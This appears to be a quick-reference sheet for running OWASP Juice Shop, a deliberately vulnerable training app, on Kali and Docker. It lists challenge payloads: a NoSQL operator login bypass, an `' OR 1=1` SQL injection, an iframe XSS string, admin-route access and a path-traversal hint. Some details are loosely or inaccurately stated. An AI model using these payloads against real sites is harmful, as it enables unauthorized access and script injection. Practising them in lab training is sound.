# Introduction
+ OWASP Juice Shop is an intentionally insecure JavaScript (Node.js/Angular) web application written for security trainings and CTFs.
+ It is designed as a "web challenges OS": every bug rewards you with a scoreboard challenge, from SQLi to crypto flaws to broken access control.
+ Consistently among the best-rated vulnerable apps — modern stack, real SPA behavior, Docker-ready, with a free scoreboard/hints UI.
+ Kali ships `juice-shop-start` / `juice-shop-stop` helpers to bring it up on **port 3000** with no setup.

# Commands
1. **Start Juice Shop:**
```bash
$ juice-shop-start
```
+ Launches the Node app; browse http://localhost:3000 when you see the ready log.

2. **Stop it:**
```bash
$ juice-shop-stop
```

3. **Log in bypass with NoSQL injection into the login form:**
```json
{ "email": { "$ne": null }, "password": { "$ne": null } }
```
+ The email/password fields accept object-type input on the vulnerable endpoint — the classic Mongo operator injection challenge.

4. **Same idea in the string form for SQLi challenges:**
```text
' OR 1=1 -- -
```
+ Solves several login-order challenges; later ones need the JSON object decay instead.

5. **XSS challenges — shop review form:**
```html
<iframe src="javascript:alert('xss')">
```
+ Some challenges only trigger `alert()` if you defeat the sanitizer variant in play — read the scoreboard hint text.

6. **Admin-panel access via IDOR / privilege escalation:**
```text
/admin/#/administration
```
+ The route is client-side hidden; reaching it directly + finding the JWT tamper shows broken access control.

7. **Check the full challenge list with the scoreboard config:** scoreboard.yml in the official repo, or just inspect from the UI menu.

## Challenges roadmap
+ Start: Login bypass, DOM XSS, view `./ftp` directory listing, null-byte file path traversal (`..%2fftp`).
+ Mid: "access the /administration route with a stolen JWT", privilege-escalation data exfil, crypto challenge (md5 of email).
+ Boss-level: B2B order fraud, "score board" challenge itself, and "RCE" bug-bounty-grade puzzles.

## Notes
+ Install on Kali: `apt install juice-shop` (ships the start/stop helpers).
+ Arch: `pacman -S nodejs` + `git clone https://github.com/juice-shop/juice-shop && npm install && npm start`, or the always-smooth Docker: `docker run -d -p 3000:3000 bkimminich/juice-shop`.
+ Port 3000 is the default; if startup fails, look for a Node/permission error — stop and re-run with `juice-shop-stop` first.
+ Perfect with Burp Suite: proxy 3000 and use the vulnerable API pages for active-scan demos.
+ Hacking scripts and the official walkthrough book (free PDF) are in the juice-shop repo — good fast reference while teaching.
